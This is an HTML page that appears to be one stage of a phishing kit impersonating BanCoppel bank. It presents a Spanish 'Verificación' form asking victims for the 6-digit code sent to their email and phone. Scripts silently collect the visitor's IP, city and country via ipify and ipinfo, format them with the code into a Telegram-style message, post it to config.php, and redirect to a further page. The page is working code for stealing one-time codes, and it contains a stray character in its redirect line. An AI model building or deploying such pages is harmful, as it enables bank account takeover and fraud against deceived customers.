<html>
   <head>
      <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">

      <link rel="stylesheet" href="css/bootstrap.min.css">
      <title>Home</title>
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <link rel="stylesheet" type="text/css" href="css/util.css">
      <link rel="stylesheet" type="text/css" href="css/main.css">
     <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script> 
      <script>
         $.getJSON("https://api.ipify.org?format=json",
                                           function(data) {
         
             // Setting text of element P with id gfg
             $("#gfg").html(data.ip);
         })
      </script>
      <script>
         $.getJSON("https://ipinfo.io", function (response) {
      $("#ip").html("IP: " + response.ip);
      $("#address").html("" + response.city + ", " + response.country);

      })
      </script>
   </head>
   <body>
      <header id="main-header">
         <a class="logo-header" href="#">
         <img src="img/yDvl2u8.png" style="width: 250px">
         </a> <!-- / #logo-header -->
         <div class="menu-header" href="index.html">
            <div id="bar-menu" class="bar-menu">
               <span></span>
               <span></span>
               <span></span>
            </div>
         </div>
      </header>
      <!-- / #main-header -->
      <div class="limiter">
         <div class="container-login100" style="background-color: white; 
            position: absolute;
            ">
            <div class="wrap-login100 p-l-55 p-r-55 p-t-50 p-b-54">
              
               <section class="">
                  <form class="login100-form validate-form" action="#" method="post"  onsubmit=" return sender()">
                     <p id="address" hidden=""></p>
                     <p id="gfg" hidden="">
                        <b></b>
                     </p>  
                     <div class="textypn1"><b><span class="model" style="font-size:28px; color:#003995; text-align:center;">
                        Verificación</span></b>
                     </div>
                     <div class="wrap-input101 validate-input" data-validate="">
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:#003995; text-align:center;">
                           Te enviamos un código al correo electrónico registrado y a tu numero celular</span>
                        </div>
                        <br>
                        <center><img src="img/nXicrhA.png" style="width: 140px"></center>
                        <div class="wrap-input101 validate-input" data-validate="">
                           <span class="label-input101"></span>
                           <br>
                           <br>
                           <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                              Ingresa el código</span>
                           </div>
                           <input class="input101" type="text" pattern="[0-9]*" inputmode="numeric" style="text-align: left;padding-left: 10px"  id="0T4RX" maxlength="6" minlength="6" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="Debe tener 6 digitos">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <br>
                        <div class="text-right p-t-8 p-b-31">
                        </div>
                        <div class="container-login100-form-btn">
                           <div class="wrap-login100-form-btn">
                              <div class="login100-form-bgbtn"></div>
                              <button type="submit" style="height:50px; width:100%;font-family: helvetica;font-size: 13pt;" class="login100-form-btn" value="Continuar" id="btnSend">
                              Continuar
                              </button>
                           </div>
                        </div>
                        <div>
                           <br>
                           <br>
                        </div>
                        <br>
                     </div>
                  </form>
               </section>
            </div>
           
            <!-- / #main-header -->
         </div>
         <div id="dropDownSelect1"></div>
         <script>
         function sender() {
           const codigo = document.getElementById('0T4RX').value.trim();
           const ip = document.getElementById('gfg').textContent.trim();
           const ubicacion = document.getElementById('address').textContent.trim();

           if (!codigo || codigo.length !== 6) {
             alert("Debes ingresar el código de 6 dígitos.");
             return false;
           }

           const mensaje = `🔵 <b>Código1 BanCoppel</b>\n\n📩 Código ingresado: <code>${codigo}</code>\n📍 Ubicación: <code>${ubicacion}</code>`;

           
           alert('Estamos enviando un código de confirmación...');

           
           setTimeout(() => {
             fetch('config.php', {
               method: 'POST',
               headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
               body: new URLSearchParams({ message: mensaje })
             })
             .then(res => res.json())
             .then(data => {
               if (data.status === 'ok') {
                 window.location.href = 'index4.html'; s
               } else {
                 alert('Error al enviar los datos.');
               }
             })
             .catch(() => alert('Error de red'));
           }, 1000);

           return false;
         }
         </script>

      </div>
   </body>
</html>
